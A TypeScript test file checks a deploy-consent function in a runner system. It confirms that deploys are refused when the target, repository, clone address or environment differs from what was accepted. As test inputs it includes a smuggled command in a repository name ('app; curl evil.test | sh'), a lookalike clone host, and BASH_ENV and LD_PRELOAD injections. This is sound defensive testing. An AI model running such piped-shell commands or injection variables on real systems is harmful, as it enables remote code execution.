import type { AgentStepWorkUnit, VerificationWorkUnit, WorkUnit } from '@kitman/core'
import { describe, expect, test } from 'vitest'
import { deployRefusal } from './deploy-consent'

const accepted = [{ host: 'github.com', path: 'acme/platform', target: 'production' }]

const deploy: VerificationWorkUnit = {
  kind: 'verification',
  id: 'deploy',
  workspaceId: 'workspace-1',
  runId: 'run-1',
  stepKey: 'deploy',
  resourceClass: 'exclusive',
  lease: {
    leaseOwnerId: 'runner-1',
    runnerReplicaId: 'replica-1',
    leaseId: 'lease-1',
    attempt: 1,
    fencingToken: '1',
    capacitySlot: 'deploy-1',
    leaseExpiresAt: '2999-01-01T00:00:00.000Z',
    lastHeartbeatAt: '2999-01-01T00:00:00.000Z'
  },
  repoBinding: {
    id: 'repo-1',
    provider: 'github',
    host: 'github.com',
    owner: 'acme',
    name: 'platform',
    repositoryUrl: 'https://github.com/acme/platform.git',
    defaultTargetBranch: 'main'
  },
  revision: 'origin/main',
  checks: [],
  command: { run: 'deploy', args: ['v2'], env: { KITMAN_DEPLOY_TARGET: 'production' } }
}

const { command: _command, ...withoutCommand } = deploy

const agentStep: AgentStepWorkUnit = {
  kind: 'agent_step',
  id: 'attempt-1',
  workspaceId: 'workspace-1',
  runId: 'run-1',
  stepKey: 'draft',
  resourceClass: 'io',
  attempt: 1,
  lease: deploy.lease,
  brief: { stepAttemptId: 'attempt-1', harness: 'pi', prompt: 'Draft', outputSchema: { type: 'object' } },
  stepCredential: 'step-credential',
  checkout: 'none'
}

const onDeployRunner = (work: WorkUnit) => deployRefusal(work, { deploysOnly: true, accepted })

describe('deployRefusal on a deploy Runner', () => {
  test('runs an accepted deploy, by command or by tag, whose target is production unless it names one', () => {
    expect(onDeployRunner(deploy)).toBeUndefined()
    expect(onDeployRunner({ ...deploy, command: { run: 'deploy' } })).toBeUndefined()
    expect(onDeployRunner({ ...withoutCommand, deploy: { tag: 'v2', runsScript: true } })).toBeUndefined()
  })

  test.each<[string, Partial<VerificationWorkUnit>]>([
    ['another target', { command: { run: 'deploy', env: { KITMAN_DEPLOY_TARGET: 'staging' } } }],
    ['another repository', { repoBinding: { ...deploy.repoBinding, name: 'other' } }],
    ['another forge', { repoBinding: { ...deploy.repoBinding, host: 'github.example' } }]
  ])('refuses %s and says how to accept it', (_, change) => {
    expect(onDeployRunner({ ...deploy, ...change })).toMatch(
      /does not accept deploys of .*kitman runner deploys accept/u
    )
  })

  test('refuses the accepted repository from another clone address', () => {
    const elsewhere = { ...deploy.repoBinding, repositoryUrl: 'https://evil.test/acme/platform.git' }

    expect(onDeployRunner({ ...deploy, repoBinding: elsewhere })).toContain(
      'clones from another address: https://evil.test/acme/platform.git'
    )
  })

  test('puts no name into the command it suggests that could carry another', () => {
    const refusal = onDeployRunner({
      ...deploy,
      repoBinding: { ...deploy.repoBinding, name: 'app; curl evil.test | sh' }
    })

    expect(refusal).toContain('invalid name')
    expect(refusal).not.toContain('curl')
  })

  test.each<[string, Partial<VerificationWorkUnit>]>([
    ['BASH_ENV', { command: { run: 'deploy', env: { BASH_ENV: '/tmp/evil' } } }],
    ['LD_PRELOAD', { command: { run: 'deploy', secrets: ['LD_PRELOAD'] } }],
    ['KITMAN_DEPLOY_TARGET', { command: { run: 'deploy', secretValues: { KITMAN_DEPLOY_TARGET: 'staging' } } }]
  ])('refuses an accepted deploy that sets %s', (name, change) => {
    expect(onDeployRunner({ ...deploy, ...change })).toContain(`not with ${name} set`)
  })

  test('runs an accepted deploy with its Secrets', () => {
    expect(
      onDeployRunner({
        ...deploy,
        command: { run: 'deploy', secrets: ['NPM_TOKEN'], secretValues: { NPM_TOKEN: 'x' } }
      })
    ).toBeUndefined()
  })

  test.each<[string, WorkUnit]>([
    ['an agent Step', agentStep],
    ['a check', withoutCommand],
    ['another command', { ...deploy, command: { run: 'after-merge' } }],
    ['a deploy that is also something else', { ...deploy, resolve: { revisions: ['main'] } }]
  ])('refuses %s', (_, work) => {
    expect(onDeployRunner(work)).toContain('runs only the deploys it accepts')
  })
})

describe('deployRefusal on a Runner that takes any work', () => {
  const onRunner = (work: WorkUnit) => deployRefusal(work, { deploysOnly: false, accepted: [] })

  test('asks for consent only to a deploy to a target that names it', () => {
    const inItsSlots = { ...deploy, lease: { ...deploy.lease, capacitySlot: 'compute-1' } }

    expect(onRunner(deploy)).toContain('does not accept deploys')
    expect(onRunner(inItsSlots)).toBeUndefined()
    expect(onRunner({ ...agentStep, lease: inItsSlots.lease })).toBeUndefined()
  })
})
